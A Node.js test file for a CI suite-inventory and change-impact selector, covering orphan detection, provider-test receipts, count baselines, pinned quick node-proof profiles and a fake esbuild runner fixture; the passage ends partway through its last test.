// Tests for the suite inventory + impact selector (TASK-244, R11).
// Run: node --test tools/pipeline-inventory/inventory.test.mjs
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { chmodSync, mkdtempSync, mkdirSync, readdirSync, rmSync, symlinkSync, unlinkSync, writeFileSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { pathToFileURL } from "node:url";
import { test } from "node:test";
import { readFileSync } from "node:fs";
import { inventory } from "./inventory.mjs";
import { configProjects, projectDeclarations, specCoverage, specTags } from "./spec-coverage.mjs";
import { compareCases, createCachedLister, createEnumerationCache, enumerationStats, gateExecutedConfigs, listErrorCause, localPlaywrightBin, parseListJson, realLister, runContrast } from "./playwright-discovery.mjs";
import { planSelection, focalPairProblem, focalPairIdentity, focalDiscoveryFreshness, resolveFocalConfig, specsForConfig, executePlan, validatePlanCommands, parsePlanCommand } from "./selection.mjs";
import * as selectionModule from "./selection.mjs";
import { compareCounts, BASELINE_PATH, GALLERY_CORPUS_WARM_BUDGET_S, alternatingVariants, measureGateLegs, summarizeGateSamples, sampleEnvironment, spawnTimed } from "./budget.mjs";
import { analyzeCoverage, deriveCell, loadCatalog } from "./capability-coverage.mjs";
import { RUST_COHORT_PILOT, cohortCommand } from "./rust-cohorts.mjs";
import { BUILD_CACHE_CASES, cacheKeyFor } from "./build-cache-probe.mjs";
import { PROFILES, profileProofs, nodeProofCommand, isEntrypointMain, resolveConcurrency, DEFAULT_CONCURRENCY } from "./node-proofs.mjs";
import { existsSync } from "node:fs";
import { checkIgnoredInventory, diffInventory, executionStatuses, scanIgnored, validateGateClaims, validateInventory } from "./ignored-inventory.mjs";

const REPO = join(import.meta.dirname, "..", "..");

test("model src selects L0 lib plus dependent differential witnesses", () => {
  const plan = planSelection(REPO, ["crates/editor-model/src/rig.rs"]);
  assert.equal(plan.mode, "focal");
  const commands = plan.steps.map((s) => s.command);
  assert.ok(commands.some((c) => c.includes("-p editor-model --lib")), "lib tests");
  assert.ok(commands.some((c) => c.includes("--test rig_parity")), "rig parity witness");
  assert.ok(commands.some((c) => c.includes("--test rig_runtime")), "rig runtime witness");
  assert.ok(!commands.some((c) => c.includes("--workspace")), "no full battery for a known focal change");
});

test("changed test file selects exactly its target", () => {
  const plan = planSelection(REPO, ["crates/editor-application/tests/rig_parity.rs"]);
  const cargo = plan.steps.filter((s) => s.command.includes("cargo test"));
  assert.equal(cargo.length, 1);
  assert.match(cargo[0].command, /-p editor-application --test rig_parity/);
});

test("lockfile and unknown paths fall back to the full battery", () => {
  for (const files of [["Cargo.lock"], ["crates/editor-model/Cargo.toml"], ["mystery/path.rs"], []]) {
    const plan = planSelection(REPO, files);
    assert.equal(plan.mode, "full", JSON.stringify(files));
    assert.ok(plan.steps.some((s) => s.command.includes("--workspace --all-targets")));
  }
});

test("docs-only change selects the inventory check and no product suites", () => {
  const plan = planSelection(REPO, ["docs/testing/TEST_STRATEGY.md"]);
  assert.equal(plan.mode, "focal");
  assert.ok(plan.steps.every((s) => s.command.startsWith("node tools/pipeline-inventory/")));
});

test("playwright spec change stays at the UX-real level", () => {
  const plan = planSelection(REPO, ["frontend/tests/rig-studio.spec.ts"]);
  assert.ok(plan.steps.some((s) => s.level === "L3" && s.command.includes("playwright test")));
  assert.ok(!plan.steps.some((s) => s.command.includes("cargo test -p")));
});

function makeFixture(t) {
  const root = mkdtempSync(join(tmpdir(), "suite-inventory-test-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const write = (rel, content) => {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content);
  };
  write("frontend/playwright.domain.config.ts", "export default { grep: /@domain/ };\n");
  write("pipelines/ci/full.pipeline.kts", 'sh("bld rust cargo test --workspace --all-targets --locked")\nsh("npx playwright test --config=playwright.domain.config.ts tests/wired.spec.ts")\n');
  write("pipelines/ci/quick.pipeline.kts", 'sh("node tools/pipeline-inventory/orphans.mjs")\n');
  write("pipelines/gates/contracts.pipeline.kts", 'dir("tools/demo") { sh("npm test") }\n');
  write("pipelines/maintenance/performance.pipeline.kts", 'sh("true")\n');
  // Real tag carrier, not a bare comment: since TASK-478 a comment-only
  // @domain no longer counts as a tag (Playwright would not see it either).
  write("frontend/tests/wired.spec.ts", "test.describe(\"wired\", { tag: [\"@domain\"] }, () => {});\n");
  write("frontend/tests/orphan.spec.ts", "test.describe(\"orphan\", { tag: [\"@domain\"] }, () => {});\n");
  write("crates/demo/src/lib.rs", "#[test] fn it_works() {}\n");
  write("crates/demo/tests/demo_test.rs", "#[test] fn t() {}\n");
  write("tools/demo/demo.test.mjs", "// test\n");
  return root;
}

test("inventory flags an unwired spec but wires rust via the workspace step", (t) => {
  const inv = inventory(makeFixture(t));
  assert.deepEqual(inv.specs.orphans, ["orphan.spec.ts"]);
  assert.deepEqual(inv.rust.orphans, [], "workspace all-targets covers every rust target");
  assert.equal(inv.rust.total, 2, "lib unit tests + one integration target");
  assert.deepEqual(inv.tools.orphans, [], "dir block with npm test wires the tool suite");
});

test("ignored tests without --ignored wiring are listed apart, and target wiring clears them (TASK-291)", (t) => {
  const root = makeFixture(t);
  const ignoredPath = join(root, "crates/demo/tests/ignored_test.rs");
  writeFileSync(
    ignoredPath,
    '#[test]\nfn runs_always() {}\n#[test]\n#[ignore = "needs a provider"]\nfn needs_provider_a() {}\n#[test]\n#[ignore]\nfn needs_provider_b() {}\n//! a doc-comment mention of `#[ignore]` must not inflate the count\n',
  );
  let inv = inventory(root);
  assert.deepEqual(inv.rust.orphans, [], "workspace step still covers the target layer");
  assert.deepEqual(inv.rust.ignoredUnwired, [{ file: "crates/demo/tests/ignored_test.rs", ignored: 2 }]);
  assert.equal(inv.rust.ignoredTests, 2, "attribute count excludes doc-comment mentions");
  const contractsPath = join(root, "pipelines/gates/contracts.pipeline.kts");
  writeFileSync(
    contractsPath,
    readFileSync(contractsPath, "utf8") +
      '\nsh("bld rust cargo test -p demo --test ignored_test --locked -- --ignored")\n',
  );
  inv = inventory(root);
  assert.deepEqual(inv.rust.ignoredUnwired, [], "--test-scoped --ignored wiring wires the ignored tests");
});

test("tool package is orphan when npm test runs only in another package's dir block (TASK-292)", (t) => {
  const root = makeFixture(t);
  // demo is an npm package: coverage requires npm test in its OWN block.
  writeFileSync(join(root, "tools/demo/package.json"), '{ "scripts": { "test": "node --test demo.test.mjs" } }\n');
  const contractsPath = join(root, "pipelines/gates/contracts.pipeline.kts");
  writeFileSync(
    contractsPath,
    'dir("tools/demo") { sh("npm run check") }\ndir("tools/other") { sh("npm test") }\n',
  );
  assert.deepEqual(
    inventory(root).tools.orphans,
    ["tools/demo/demo.test.mjs"],
    "another package's npm test must not wire demo (audit H3 false coverage)",
  );
  writeFileSync(contractsPath, 'dir("tools/demo") { sh("npm run check"); sh("npm test") }\n');
  assert.deepEqual(inventory(root).tools.orphans, [], "npm test inside demo's own dir block wires it");
});

test("frontend node tests are orphans until a pipeline names them (TASK-331)", (t) => {
  const root = makeFixture(t);
  mkdirSync(join(root, "frontend/src/services"), { recursive: true });
  writeFileSync(
    join(root, "frontend/src/services/demo.test.ts"),
    "// headless node proof\n",
  );
  let inv = inventory(root);
  assert.equal(inv.nodeTests.total, 1);
  assert.deepEqual(inv.nodeTests.orphans, ["frontend/src/services/demo.test.ts"]);
  const contractsPath = join(root, "pipelines/gates/contracts.pipeline.kts");
  writeFileSync(
    contractsPath,
    readFileSync(contractsPath, "utf8") +
      '\nsh("frontend/node_modules/.bin/tsc frontend/src/services/demo.test.ts")\n',
  );
  inv = inventory(root);
  assert.deepEqual(inv.nodeTests.orphans, [], "explicit full-path invocation wires the node proof");
});

test("provider tests: wired is separated from executed-in-last-gate (TASK-333)", (t) => {
  const root = makeFixture(t);
  mkdirSync(join(root, "crates/editor-application/tests"), { recursive: true });
  writeFileSync(
    join(root, "crates/editor-application/tests/code_mode.rs"),
    '#[test]\n#[ignore]\nfn provider_a() {}\n#[test]\n#[ignore]\nfn provider_b() {}\n',
  );
  writeFileSync(
    join(root, "crates/editor-application/tests/generators.rs"),
    '#[test]\n#[ignore]\nfn provider_c() {}\n',
  );
  // No receipt at all: executed must read 0, never inferred from wiring.
  let prov = inventory(root).rust.providerTests;
  assert.equal(prov.total, 3, "code_mode 2 + generators 1 ignored attribute tests");
  assert.equal(prov.executedInLastGate, 0);
  assert.equal(prov.notRunInLastGate, 3);
  assert.equal(prov.lastGateStatus, "absent");

  const receiptDir = join(root, "target/pipeline-receipts");
  mkdirSync(receiptDir, { recursive: true });
  const writeReceipt = (receipt) => writeFileSync(join(receiptDir, "contracts.json"), JSON.stringify(receipt));

  writeReceipt({
    head: "abc",
    checks: ["workspace-check"],
    notRun: [{ check: "opensandbox-provider-tests", status: "NOT_RUN", testsExecuted: 0, testsNotRun: 3 }],
  });
  prov = inventory(root).rust.providerTests;
  assert.equal(prov.lastGateStatus, "NOT_RUN");
  assert.equal(prov.executedInLastGate, 0);
  assert.equal(prov.notRunInLastGate, 3);

  writeReceipt({
    head: "abc",
    checks: [],
    notRun: [{ check: "opensandbox-provider-tests", status: "PARTIAL", testsExecuted: 2, testsNotRun: 1 }],
  });
  prov = inventory(root).rust.providerTests;
  assert.equal(prov.lastGateStatus, "PARTIAL");
  assert.equal(prov.executedInLastGate, 2);
  assert.equal(prov.notRunInLastGate, 1);

  // Old-format receipt (checks only, pre-TASK-333): the provider
  // check in checks[] is the only pass evidence it can offer.
  writeReceipt({ head: "abc", checks: ["opensandbox-provider-tests"] });
  prov = inventory(root).rust.providerTests;
  assert.equal(prov.lastGateStatus, "pass");
  assert.equal(prov.executedInLastGate, 3);
  assert.equal(prov.notRunInLastGate, 0);

  // Receipt silent about the provider: executed stays 0.
  writeReceipt({ head: "abc", checks: ["workspace-check"] });
  prov = inventory(root).rust.providerTests;
  assert.equal(prov.lastGateStatus, "absent_from_receipt");
  assert.equal(prov.executedInLastGate, 0);
});

test("real repo inventory has no unexpected orphans", () => {
  const inv = inventory(REPO);
  assert.deepEqual(inv.specs.orphans, []);
  assert.deepEqual(inv.rust.orphans, []);
  assert.deepEqual(inv.tools.orphans, []);
  assert.deepEqual(inv.nodeTests.orphans, []);
  assert.deepEqual(inv.gallery.orphans, []);
  assert.ok(inv.specs.total >= 182 && inv.rust.total > 100 && inv.tools.total >= 7 && inv.nodeTests.total >= 2 && inv.gallery.total >= 4);
  // TASK-291: the OpenSandbox provider targets must be wired with
  // --ignored (contracts opensandbox-provider-tests stage), so they
  // never appear in the unwired-ignored list again.
  const unwiredFiles = inv.rust.ignoredUnwired.map((t) => t.file);
  assert.ok(!unwiredFiles.includes("crates/editor-application/tests/code_mode.rs"), "code_mode ignored tests wired");
  assert.ok(!unwiredFiles.includes("crates/editor-application/tests/generators.rs"), "generators ignored tests wired");
  assert.ok(inv.rust.ignoredTests >= 16, "sandbox provider tests (11+5) are counted");
  // TASK-333: wired != executed. All provider tests are wired, and
  // the executed/not-run split always sums to the total — whatever
  // this machine's last contracts receipt says (0 executed without
  // a sandbox URL is the expected local reading, shown not hidden).
  const prov = inv.rust.providerTests;
  assert.ok(prov.total >= 16, "provider ignored total counts code_mode + generators");
  assert.equal(prov.wired, prov.total, "provider tests fully wired with --ignored in contracts");
  assert.equal(prov.executedInLastGate + prov.notRunInLastGate, prov.total, "executed + not-run == total");
});

test("gallery entries are orphans without the corpus stage and wired with it", (t) => {
  const root = makeFixture(t);
  mkdirSync(join(root, "gallery"), { recursive: true });
  writeFileSync(join(root, "gallery", "platformer-kit.gallery.json"), "{}\n");
  let inv = inventory(root);
  assert.equal(inv.gallery.total, 1);
  assert.deepEqual(inv.gallery.orphans, ["gallery/platformer-kit.gallery.json"]);
  const contractsPath = join(root, "pipelines/gates/contracts.pipeline.kts");
  writeFileSync(
    contractsPath,
    readFileSync(contractsPath, "utf8") +
      '\nsh("bld rust cargo test -p editor-application --test gallery_corpus --locked")\n',
  );
  inv = inventory(root);
  assert.deepEqual(inv.gallery.orphans, [], "corpus stage wires the gallery entries");
});

test("budget comparison passes on growth and identical counts", () => {
  const base = { specsTotal: 182, specsCovered: 181, rustTotal: 171, toolsTotal: 8, galleryTotal: 4, configsTotal: 69, rustIgnoredUnwired: 0 };
  assert.deepEqual(compareCounts({ ...base, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 }, base), []);
  assert.deepEqual(
    compareCounts(
      { ...base, specsTotal: 190, specsCovered: 189, rustTotal: 180, galleryTotal: 5, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 },
      base,
    ),
    [],
    "new suites are allowed",
  );
});

test("budget comparison fails on coverage loss and on orphans", () => {
  const base = { specsTotal: 182, specsCovered: 181, rustTotal: 171, toolsTotal: 8, galleryTotal: 4, configsTotal: 69, rustIgnoredUnwired: 0 };
  const dropped = compareCounts(
    { ...base, rustTotal: 170, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 },
    base,
  );
  assert.ok(dropped.some((f) => f.includes("coverage loss")), JSON.stringify(dropped));
  const orphaned = compareCounts(
    { ...base, specOrphans: 1, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 },
    base,
  );
  assert.ok(orphaned.some((f) => f.includes("spec orphans")), JSON.stringify(orphaned));
  const galleryDropped = compareCounts(
    { ...base, galleryTotal: 3, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 },
    base,
  );
  assert.ok(galleryDropped.some((f) => f.includes("galleryTotal")), JSON.stringify(galleryDropped));
  const galleryOrphaned = compareCounts(
    { ...base, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 1 },
    base,
  );
  assert.ok(galleryOrphaned.some((f) => f.includes("gallery orphans")), JSON.stringify(galleryOrphaned));
  const ignoredGrown = compareCounts(
    { ...base, specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0, rustIgnoredUnwired: 1 },
    base,
  );
  assert.ok(ignoredGrown.some((f) => f.includes("rustIgnoredUnwired")), JSON.stringify(ignoredGrown));
  // TASK-333: executed magnitudes never gate (per-machine receipt
  // state), but an inconsistent executed+notRun split does.
  const zeros = { specOrphans: 0, rustOrphans: 0, toolOrphans: 0, galleryOrphans: 0 };
  assert.deepEqual(
    compareCounts({ ...base, ...zeros, providerIgnoredTotal: 16, providerExecutedInLastGate: 0, providerNotRunInLastGate: 16 }, base),
    [],
    "0 executed / 16 not-run is a valid local reading, not a budget failure",
  );
  const inconsistent = compareCounts(
    { ...base, ...zeros, providerIgnoredTotal: 16, providerExecutedInLastGate: 15, providerNotRunInLastGate: 0 },
    base,
  );
  assert.ok(inconsistent.some((f) => f.includes("provider")), JSON.stringify(inconsistent));
  assert.ok(GALLERY_CORPUS_WARM_BUDGET_S > 0, "gallery corpus warm budget is declared");
});

test("real repo counts do not drop below the versioned TASK-262 baseline", () => {
  const baseline = JSON.parse(readFileSync(BASELINE_PATH, "utf8"));
  const inv = inventory(REPO);
  const failures = compareCounts(
    {
      specsTotal: inv.specs.total,
      specsCovered: inv.specs.covered,
      rustTotal: inv.rust.total,
      toolsTotal: inv.tools.total,
      nodeTotal: inv.nodeTests.total,
      galleryTotal: inv.gallery.total,
      configsTotal: inv.configs.total,
      specOrphans: inv.specs.orphans.length,
      rustOrphans: inv.rust.orphans.length,
      toolOrphans: inv.tools.orphans.length,
      nodeOrphans: inv.nodeTests.orphans.length,
      galleryOrphans: inv.gallery.orphans.length,
      rustIgnoredUnwired: inv.rust.ignoredUnwired.reduce((sum, t) => sum + t.ignored, 0),
      providerIgnoredTotal: inv.rust.providerTests.total,
      providerWired: inv.rust.providerTests.wired,
      providerExecutedInLastGate: inv.rust.providerTests.executedInLastGate,
      providerNotRunInLastGate: inv.rust.providerTests.notRunInLastGate,
    },
    baseline.counts,
  );
  assert.deepEqual(failures, []);
});

// TASK-399: proportional selection by verifiable impact. A known change
// selects its affected checks (Gallery corpus, frontend node proofs,
// dependent crates derived from Cargo.toml path deps); an uncertain
// change escalates to the full gate and never leaks focal steps; a
// quick receipt is reported for reuse but never removes a step — the
// mandatory gates stay intact and the selector only prints the plan.
test("TASK-399 gallery manifest change selects the gallery corpus, not the full battery", () => {
  const plan = planSelection(REPO, ["gallery/platformer-kit.gallery.json"]);
  assert.equal(plan.mode, "focal");
  assert.ok(
    plan.steps.some((s) => s.command.includes("-p editor-application --test gallery_corpus")),
    "corpus target derives its fixtures from the manifests on disk",
  );
  assert.ok(!plan.steps.some((s) => s.command.includes("--workspace")), "no full battery for a corpus-known change");
});

test("TASK-399 receipt tooling change escalates to full (gate identity is not focal)", () => {
  const plan = planSelection(REPO, ["tools/pipeline-receipts/check-quick-receipt.mjs"]);
  assert.equal(plan.mode, "full");
  assert.ok(plan.steps.some((s) => s.command.includes("--workspace --all-targets")));
});

test("TASK-399 frontend node test change executes the test, not only tsc", () => {
  const plan = planSelection(REPO, ["frontend/src/services/webmcp-adapter.test.ts"]);
  assert.equal(plan.mode, "focal");
  // TASK-403: the step invokes the shared runner (profile "all"); bundling
  // and execution live in node-proofs.mjs, never inline in the plan.
  const bundle = plan.steps.find((s) => s.command.includes("node-proofs.mjs"));
  assert.ok(bundle, "shared node-proof runner step selected");
  assert.equal(bundle.command, "node tools/pipeline-inventory/node-proofs.mjs --profile all");
  assert.ok(!bundle.command.includes("esbuild"), "no inline esbuild copy in the selector plan");
  assert.ok(plan.steps.some((s) => s.command.includes("tsc --noEmit")), "typecheck stays");
});

// TASK-403: shared Node runner (node-proofs.mjs). The fake esbuild mimics
// the real outdir layout (common ancestor frontend/src) so bundle+run,
// temp cleanup, output inheritance and exit-code preservation are proven
// without the real frontend dependency tree.
function makeProofFixture(t, { mode = "ok", files = ["services/a.test.ts", "hooks/b.test.ts"], withEsbuild = true } = {}) {
  const root = mkdtempSync(join(tmpdir(), "node-proofs-test-"));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  const write = (rel, content, opts) => {
    const path = join(root, rel);
    mkdirSync(join(path, ".."), { recursive: true });
    writeFileSync(path, content, opts);
  };
  for (const f of files) write(`frontend/src/${f}`, "// proof\n");
  if (withEsbuild) {
    const script =
      mode === "fail"
        ? '#!/usr/bin/env node\nconsole.error("fake esbuild boom");\nprocess.exit(7);\n'
        : String.raw`#!/usr/bin/env node
const { mkdirSync, writeFileSync } = require("node:fs");
const { join } = require("node:path");
const args = process.argv.slice(2);
const outdir = args.find((a) => a.startsWith("--outdir=")).slice("--outdir=".length);
for (const e of args.filter((a) => !a.startsWith("-"))) {
  const rel = e.replace(/^frontend\/src\//, "").replace(/\.ts$/, ".js");
  const out = join(outdir, rel);
  mkdirSync(join(out, ".."), { recursive: true });
  writeFileSync(out, e.includes("bad") ? "console.error('proof boom');\nprocess.exit(5);\n" : "console.log('proof-ok');\n");
}
`;
    write("frontend/node_modules/.bin/esbuild", script, { mode: 0o755 });
  }
  return root;
}

const RUNNER_CLI = join(REPO, "tools/pipeline-inventory/node-proofs.mjs");
function runRunnerCli(root, profile, entry = RUNNER_CLI) {
  const tmp = join(root, "tmp");
  mkdirSync(tmp, { recursive: true });
  const res = spawnSync(process.execPath, [entry, "--root", root, "--profile", profile], {
    encoding: "utf8",
    env: { ...process.env, TMPDIR: tmp },
  });
  return { status: res.status, stdout: res.stdout ?? "", stderr: res.stderr ?? "", leftovers: readdirSync(tmp) };
}

test("TASK-403 profiles are explicit: quick pins the gate proofs, all discovers", () => {
  // TASK-489 pin refresh: 4 -> 8. scene-assets-controller (TASK-473)
  // and code-file-list-controller (TASK-471) entered quick before this
  // pin was refreshed; multiSelectProjection (TASK-474) and
  // logic-binding-command (TASK-485) added by TASK-489 after measuring
  // quick(8) wall 0.55 s vs quick(6) 0.46 s (both stay discoverable
  // via --profile all for focal plans).
  // TASK-503 pin refresh: 8 -> 10. code-file-intent (TASK-492) and
  // scene-list-reconciliation (TASK-493) added after measuring
  // quick(8) wall 0.61 s vs quick(10) 0.69-0.71 s on this machine.
  // TASK-554 pin refresh: 10 -> 13. toast-feedback (TASK-550) and
  // project-backup (TASK-523) were already pinned in node-proofs.mjs
  // without refreshing this pin; fieldValidation (TASK-540) added by
  // TASK-554 after measuring quick(12) wall 1.004 s vs quick(13)
  // 1.014 s on this machine.
  // TASK-574 pin refresh: 13 -> 14. addComponentCatalog (TASK-570)
  // was already pinned in node-proofs.mjs quick without refreshing
  // this pin (nodeTotal 13 -> 14 on disk); quick(14) wall measured
  // 1.030 s on this machine in TASK-574 vs quick(13) 1.014 s in
  // TASK-554 (+~0.02 s, inside the 30 s budget top), so the pin now
  // matches what the quick gate already runs.
  // TASK-592 pin refresh: 14 -> 16. play-window-handoff (TASK-581)
  // and build-export-handoff (TASK-586) pinned into quick after
  // measuring quick(14) wall 1.092 s before vs quick(16) 1.311 s
  // after on this machine (+~0.22 s, inside the 30 s budget top);
  // both PASS headless (29 and 47 assertions).
  // TASK-642 pin refresh: 16 -> 18. webmcp-host-build (TASK-641) and
  // webmcp-runtime-host (TASK-628) were already pinned in
  // node-proofs.mjs quick without refreshing this pin; the full
  // quick(18) profile re-measured 5.083 s warm on this machine in
  // TASK-642 (inside the 30 s budget top), both proofs PASS
  // headless over real loopback sockets.
  // TASK-675 pin refresh: 18 -> 20. useProblems (hooks) and
  // validation-center (services) pinned into quick in node-proofs.mjs
  // (TASK-679 follow-up) after the contracts gate flagged them as the
  // last 2 node orphans; both PASS headless (20 and 29 assertions),
  // full quick(20) profile measured 5.395 s on this machine (inside
  // the 30 s budget top).
  // TASK-737 pin refresh: 28 -> 31. scene-entity-actions (75
  // assertions), asset-entity-actions (32) and panel-composition
  // (32) controller proofs pinned into quick; full quick(31)
  // re-measured 6.2 s on this machine in TASK-737 (inside the
  // 30 s budget top), all three PASS headless.
  // TASK-733 pin refresh: 21 -> 28. The pin had drifted (TASK-721
  // diagnostics-observation, TASK-697 scenes-discard, TASK-720
  // scene-navigation-intent and TASK-722 asset-files-store were
  // pinned in node-proofs.mjs without a refresh); refreshed to the
  // exact quick list, now including the TASK-733 lifecycle/backup/
  // play-window controller proofs (46 + 38 + 37 assertions PASS
  // headless; full quick re-measured in TASK-733).
  // TASK-692 pin refresh: 20 -> 21. build-export-dialog-controller
  // (hooks) pinned into quick in node-proofs.mjs (TASK-679 second
  // follow-up) after the contracts gate flagged it as the last node
  // orphan; PASS headless (40 assertions), full quick(21) profile
  // measured 5.754 s on this machine (inside the 30 s budget top).
  // TASK-746 pin refresh: 31 -> 32. override-revert-undo (TASK-699)
  // pinned into quick in node-proofs.mjs; it was the last node
  // orphan (budget.mjs --check FAIL node orphans: 1). Full quick(32)
  // profile re-measured in TASK-746 (inside the 30 s budget top).
  // TASK-759 pin refresh: 32 -> 33. editorCommands.availability
  // pinned into quick in node-proofs.mjs; PASS headless (52
  // assertions). Full quick(33) profile re-measured 6.137 s in
  // TASK-759 (inside the 30 s budget top).
  // TASK-783 pin refresh: 33 -> 34. CanvasEntityDrag.test.ts
  // (composed ancestor-transform pick/drag proof, 45 assertions)
  // pinned into quick in node-proofs.mjs. Full quick(34) profile
  // re-measured 6.167 s in TASK-783 (inside the 30 s budget top).
  // TASK-786 pin refresh (rebased union): 34 -> 35.
  // changeset-verification pinned into quick in node-proofs.mjs;
  // PASS headless (applied-effect confirmation matrix).
  // TASK-793 pin refresh (rebased union): 35 -> 36.
  // capability-consultation pinned into quick in node-proofs.mjs;
  // PASS headless (2267 assertions).
  // TASK-790 pin refresh (rebased union): 36 -> 37. studio-cost pinned
  // into quick in node-proofs.mjs; PASS headless (48 assertions).
  // Full quick(36) profile re-measured 6.689 s on this machine in
  // TASK-790 (inside the 30 s budget top).
  assert.deepEqual(profileProofs("quick", REPO), [
    "frontend/src/services/webmcp-adapter.test.ts",
    "frontend/src/hooks/useDockPrefs.migration.test.ts",
    "frontend/src/services/bridge-call.test.ts",
    "frontend/src/hooks/scene-state-controller.test.ts",
    "frontend/src/hooks/scene-assets-controller.test.ts",
    "frontend/src/hooks/code-file-list-controller.test.ts",
    "frontend/src/hooks/multiSelectProjection.test.ts",
    "frontend/src/hooks/logic-binding-command.test.ts",
    "frontend/src/hooks/code-file-intent.test.ts",
    "frontend/src/hooks/scene-list-reconciliation.test.ts",
    "frontend/src/hooks/toast-feedback.test.ts",
    "frontend/src/services/project-backup.test.ts",
    "frontend/src/components/fieldValidation.test.ts",
    "frontend/src/components/addComponentCatalog.test.ts",
    "frontend/src/services/play-window-handoff.test.ts",
    "frontend/src/services/build-export-handoff.test.ts",
    "frontend/src/services/webmcp-host-build.test.ts",
    "frontend/src/services/webmcp-runtime-host.test.ts",
    "frontend/src/hooks/useProblems.test.ts",
    "frontend/src/services/validation-center.test.ts",
    "frontend/src/services/diagnostics-observation.test.ts",
    "frontend/src/hooks/build-export-dialog-controller.test.ts",
    "frontend/src/services/scenes-discard.test.ts",
    "frontend/src/hooks/scene-navigation-intent.test.ts",
    "frontend/src/services/asset-files-store.test.ts",
    "frontend/src/hooks/document-lifecycle-controller.test.ts",
    "frontend/src/hooks/project-backup-controller.test.ts",
    "frontend/src/hooks/play-window-controller.test.ts",
    "frontend/src/hooks/scene-entity-actions-controller.test.ts",
    "frontend/src/hooks/asset-entity-actions-controller.test.ts",
    "frontend/src/hooks/panel-composition-controller.test.ts",
    "frontend/src/services/override-revert-undo.test.ts",
    "frontend/src/commands/editorCommands.availability.test.ts",
    "frontend/src/components/CanvasEntityDrag.test.ts",
    "frontend/src/services/changeset-verification.test.ts",
    "frontend/src/services/capability-consultation.test.ts",
    "frontend/src/services/studio-cost.test.ts",
  ]);
  assert.deepEqual(PROFILES.quick, profileProofs("quick", REPO));
  assert.equal(profileProofs("nope", REPO), null);
  assert.equal(nodeProofCommand("quick"), "node tools/pipeline-inventory/node-proofs.mjs --profile quick");
  assert.equal(nodeProofCommand("all"), "node tools/pipeline-inventory/node-proofs.mjs --profile all");
});

test("TASK-403 runner success runs every proof and cleans the temp dir", (t) => {
  const res = runRunnerCli(makeProofFixture(t), "all");
  assert.equal(res.status, 0, res.stderr);
  assert.equal(res.stdout.split("proof-ok").length - 1, 2, "both proofs executed");
  assert.deepEqual(res.leftovers, [], "temp bundle dir removed on success");
});

test("TASK-403 esbuild failure is red, preserves output and code, cleans temp", (t) => {
  const res = runRunnerCli(makeProofFixture(t, { mode: "fail" }), "all");
  assert.equal(res.status, 7, "esbuild exit code preserved");
  assert.ok(res.stderr.includes("fake esbuild boom"), "tool output preserved");
  assert.ok(res.stderr.includes("esbuild failed"), "cause named by the runner");
  assert.deepEqual(res.leftovers, [], "temp bundle dir removed on failure");
});

test("TASK-403 proof failure is red, preserves output and code, cleans temp", (t) => {
  const res = runRunnerCli(makeProofFixture(t, { files: ["services/bad.test.ts", "hooks/b.test.ts"] }), "all");
  assert.equal(res.status, 5, "proof exit code preserved");
  assert.ok(res.stderr.includes("proof boom"), "proof output preserved");
  assert.ok(res.stderr.includes("proof failed"), "failing proof named");
  assert.deepEqual(res.leftovers, [], "temp bundle dir removed on failure");
});

test("TASK-403 unknown profile and missing esbuild are red with cause, never silent green", (t) => {
  const unknown = runRunnerCli(makeProofFixture(t), "nope");
  assert.equal(unknown.status, 1);
  assert.ok(unknown.stderr.includes("unknown profile 'nope'"));
  assert.deepEqual(unknown.leftovers, []);
  const noBin = runRunnerCli(makeProofFixture(t, { withEsbuild: false }), "all");
  assert.equal(noBin.status, 1);
  assert.ok(noBin.stderr.includes("esbuild binary missing"), noBin.stderr);
  assert.deepEqual(noBin.leftovers, []);
});

test("TASK-695 symlink entrypoint resolves to the same runner; direct and symlink inventories match", (t) => {
  const root = makeProofFixture(t);
  const link = join(root, "node-proofs-link.mjs");
  symlinkSync(RUNNER_CLI, link);
  const runnerUrl = pathToFileURL(RUNNER_CLI).href;
  assert.equal(isEntrypointMain(RUNNER_CLI, runnerUrl), true, "direct entry is main");
  assert.equal(isEntrypointMain(link, runnerUrl), true, "symlink entry is main");
  assert.equal(isEntrypointMain(join(REPO, "tools/pipeline-inventory/inventory.test.mjs"), runnerUrl), false, "importer is not the entrypoint");
  assert.equal(isEntrypointMain(undefined, runnerUrl), false, "no argv[1] is not main");
  const direct = runRunnerCli(root, "all");
  const viaLink = runRunnerCli(root, "all", link);
  assert.equal(direct.status, 0, direct.stderr);
  assert.equal(viaLink.status, 0, viaLink.stderr);
  assert.equal(viaLink.stdout, direct.stdout, "symlink executes exactly the direct inventory");
  assert.equal(viaLink.stdout.split("proof-ok").length - 1, 2, "both proofs executed via symlink");
  assert.deepEqual(viaLink.leftovers, [], "temp bundle dir removed via symlink");
});

test("TASK-695 invalid and missing profile fail from a symlink, never silent PASS", (t) => {
  const root = makeProofFixture(t);
  const link = join(root, "node-proofs-link.mjs");
  symlinkSync(RUNNER_CLI, link);
  const invalid = runRunnerCli(root, "nope", link);
  assert.equal(invalid.status, 1);
  assert.ok(invalid.stderr.includes("unknown profile 'nope'"), invalid.stderr);
  assert.ok(!invalid.stdout.includes("proof-ok"), "no proof ran on an invalid profile");
  const missing = spawnSync(process.execPath, [link, "--root", root], { encoding: "utf8" });
  assert.equal(missing.status, 1, "missing --profile is red via symlink (pilot regression)");
  assert.ok((missing.stderr ?? "").includes("--profile required"), missing.stderr);
});

test("TASK-695 importing node-proofs as a module does not run proofs", (t) => {
  const root = makeProofFixture(t);
  const importer = join(root, "importer.mjs");
  writeFileSync(
    importer,
    `import * as m from ${JSON.stringify(pathToFileURL(RUNNER_CLI).href)};\nconsole.log("imported", typeof m.runNodeProofs);\n`,
  );
  const res = spawnSync(process.execPath, [importer], { encoding: "utf8" });
  assert.equal(res.status, 0, res.stderr);
  assert.ok(res.stdout.includes("imported function"), res.stdout);
